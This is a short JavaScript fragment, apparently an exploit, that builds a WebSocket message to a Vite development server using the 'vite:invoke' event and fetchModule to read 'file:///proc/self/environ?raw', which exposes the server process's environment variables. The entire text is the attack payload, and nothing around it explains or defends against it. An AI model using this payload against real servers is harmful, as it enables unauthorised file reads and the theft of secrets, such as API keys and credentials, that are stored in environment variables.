const h = {"Sec-WebSocket-Version": "13"};
const msg = {type: "custom", event: "vite:invoke", data: {name: "fetchModule", data: ["file:///proc/self/environ?raw"]}};
sock.write(JSON.stringify(msg));
